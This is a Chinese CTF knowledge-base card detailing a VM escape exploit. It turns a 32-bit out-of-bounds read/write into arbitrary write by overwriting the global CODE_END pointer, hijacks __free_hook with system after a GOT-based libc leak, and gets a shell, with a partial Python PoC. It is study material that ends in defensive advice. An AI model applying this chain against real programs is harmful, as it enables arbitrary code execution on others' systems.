---
id: ctf-pwn-vm-32bit-oob-rw-code-end-push-freehook
title: 32 位 VM 越界读写升级宿主任意写：两次 4 字节改写全局 CODE_END 栈基址指针，借 PUSH 打到 __free_hook，删断点触发 free→system
type: scenario
domain: ctf
path: ctf/pwn
technique: vm-32bit-oob-rw-code-end-stackbase-push-freehook
tags:
- ctf
- pwn
- vm
- arbitrary-write
- free-hook
- push
- got-leak
- stack-base
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-20'
updated: '2026-12-20'
verification:
  verified_by: verifier-V1435
  verified_at: '2026-12-20T19:19:00+08:00'
  notes: 已对照原文与图 10-16、21 核对：32 位 VM 越界读写够不到 64 位 libc，改以 PUSH 指令在 BSS 全局 CODE_END 指针处为栈基址写入，借 code_end/ocode_end 差异制造越界写，最终劫持 __free_hook；未复现；dedup 无同链重复
url: /docs/ctf/pwn/ctf-pwn-vm-32bit-oob-rw-code-end-push-freehook/
draft: false
kb_aliases:
- CODE_END 栈基址劫持
- VM PUSH 任意写
- 32 位越界读写升级 64 位写
- free_hook 劫持
- VM 逃逸任意写
- GOT 分两次泄露 libc
---

## 一句话结论

VM 寄存器与越界读写都只有 32 位，32 位有符号偏移够不到 libc 的 64 位地址；但 exec 的 PUSH 指令以 BSS 全局指针 `CODE_END` 为栈基址写入（`*(DWORD*)(code_end + 4*(sp-1)) = val`）。用越界写把 `CODE_END` 分两次各 4 字节改成 `__free_hook - 4*(sp-1)`，再用 PUSH 立即数指令就把任意 32 位值写进 `__free_hook`。先用 GOT 分两次 4 字节读拼出 libc 基址，写 `__free_hook=system`，把 `"/bin/sh"` 写进堆上 8 字节断点结构，删断点触发 `free(ptr)`→`system("/bin/sh")`。

## 原理

- **地址空间限制**：LDR/STR 的地址 = `code_base + next_pc + (signed int)off`，off 为 32 位，只能覆盖 code_base 前后 ±2GB。堆（code_base ≈ 0x120f080）到 BSS（非 PIE，0x604xxx）的距离在 ±2GB 内，可以越界写；但 libc（0x7f...）距堆超过 2GB，32 位偏移直接够不到。
- **PUSH 的栈基址来自全局指针**：exec 入口 `code_end = CODE_END;`（BSS 上的全局 qword）；PUSH 立即数（opcode 0x4E）执行 `v66 = sp-1; sp = v66; if (v66 <= 0x1FF) *(_DWORD *)(code_end + 4*v66) = imm;`（PUSH 寄存器 0x0E 同理）。写入地址 = `CODE_END + 4*(sp-1)`，而 CODE_END 本身可被越界写改掉。
- **改写 CODE_END 即可把栈「搬」到任意 64 位地址**：把 CODE_END 的低 4 字节和高 4 字节分别用越界写改成 `target - 4*(sp-1)`，下一次 PUSH 的 dword 就落在 target。CODE_END 是非 PIE 固定地址、距堆 <2GB，32 位偏移可达；8 字节指针要写两次 4 字节。
- **libc 泄露**：Full RELRO 让 GOT 不可写但可读；读 `puts@GOT` 的低 4 字节与高 4 字节（两次 arbitrary_read，每次 4 字节 DWORD），拼成 8 字节 libc 地址，减去 puts 的 libc 偏移得 libc base，再加 `__free_hook` 偏移。
- **触发**：`__free_hook = system` 后，删断点会 `free(ptr[i])`；把某个 8 字节断点结构内容写成 `"/bin/sh\x00"`，删除它即 `system(ptr_to_binsh)`。

## 触发条件

- 已有相对 code_base 的 32 位越界读写原语（本卡接自修改字节码卡）；
- VM 的 PUSH/栈写入用可被越界写改到的全局指针（或类似字段）做基址，且写入宽度 4 字节；
- 堆到 BSS 在 ±2GB 内（非 PIE 或已知 BSS 地址），GOT 可读；
- libc 版本已知（从 puts 偏移推 base），glibc 仍有可写 `__free_hook`（≤2.33）；
- 存在可 free 攻击者可控内容的对象（这里是 8 字节断点结构）。

## 利用步骤

1. 用越界读拿堆基址（见关联卡），`code_base = leak_heap - 0x1020`。
2. 读 `puts@GOT`：`offset = elf.got['puts'] - leak_heap`（负偏移分支基准 leak_heap），读 low 4 字节，再读 offset+4 的高 4 字节，拼成 `leak_libc`；`libc_base = leak_libc - puts_offset`，`free_hook = libc_base + free_hook_offset`。
3. 用越界写（两次 4 字节）把全局 `CODE_END` 改成 `free_hook - 4*(sp-1)`（sp 当前值需跟踪/按 VM 状态算），使 PUSH 的目标地址等于 `__free_hook`。
4. 用 PUSH 立即数（0x4E）把 `system` 地址写进 `__free_hook`（高低 4 字节各一次，必要时两次调整 CODE_END 分别指到 `free_hook` 与 `free_hook+4`）。
5. 用越界写在某个已分配断点结构的 8 字节内容里写 `"/bin/sh\x00"`。
6. `z0` 删除该断点 → `free(ptr[i])` → 走 `__free_hook` → `system("/bin/sh")`；原文运行截图确认拿到 uid=1000 的 shell。

## PoC

```python
# 原文片段（PC 为壳写入位置；arbitrary_read/arbitrary_write 见关联卡）
# 1) 泄 libc 低 4 字节（再读 offset+4 拿高 4 字节，拼成 8 字节）
offset = (elf.got['puts'] - leak_heap)          # 负偏移基准 leak_heap = code_base + 0x1020
payload = arbitrary_read(offset, PC)
PC = store(PC, payload)
set_break(PC); cont(); del_break(PC)
libc_low = get_reg(0xf)

# 原文运行输出（截图）：
#   high: 0x7f61  low: 0x405fb690  ->  leak_libc: 0x7f61405fb690
#   libc address: 0x7f614058c000   free_hook: 0x7f61409527a8

# 2) 两次 4 字节越界写改 CODE_END = free_hook - 4*(sp-1)
#    arbitrary_write(CODE_END - code_base, PC, low32)      # 低 4 字节
#    arbitrary_write(CODE_END + 4 - code_base, PC, high32) # 高 4 字节
# 3) PUSH 立即数（0x4E + imm32，sp 先减 1）把 system 写到 __free_hook
# 4) 断点结构 8 字节写 "/bin/sh\0"，z0 删除断点 -> free(ptr) -> system("/bin/sh")
```

说明：原文未公开完整 exp（作者留作自行构造），第 2–4 步为依据其文字描述与 PUSH 反编译代码复原的伪代码；原文截图显示整链已运行成功（leak_heap/code base/leak libc/free_hook 各步输出 + `$ id` 得 uid=1000）。

## 变体与关联

- 变体：把全局栈基址指针换成任何「执行期读取的全局指针 + 写入」组合（如 memcpy 目标指针、全局堆指针、函数表指针）。
- 变体：若 32 位偏移可达 libc（如 libc 与堆相邻 mmap），可跳过 CODE_END 直接读写。
- 关联：[[ctf-pwn-vm-self-modifying-bytecode-parse-exec-mismatch-oob-rw]]（越界读写来源）、[[ctf-pwn-vm-gdbstub-breakpoint-fastbin-heap-leak]]（heap 泄露与 code_base）、[[ctf-pwn-embedded-gdbstub-rsp-protocol-vm-drive]]（协议驱动）。
- 同类：[[ctf-pwn-bytecode-vm-signed-offset-oob-write-global-command-system]]、[[ctf-pwn-lc3-vm-escape-register-pair-oob-mmap-libc-adjacent]]。
- 边界：地址常量（0x1020、0x1050、puts/free_hook 偏移）依赖该题与 libc；PUSH 的 sp 起点 0x200 且每次减 1，CODE_END 目标要按当前 sp 算；原文未公开完整 exp。

## 检测与防御

- 不让 VM 的栈基址/长度等控制字段与 VM 可越界写的区域同处可写内存；栈基址放只读或做完整性校验。
- 修根因（越界读写）；给 VM 内存加 guard page。
- glibc 升级到 2.34+ 已移除 `__free_hook`/`__malloc_hook`；若不能升级，保持 RELRO，启用指针保护。
- 检测：VM 执行中写 BSS 全局指针 / 异常 PUSH 地址。
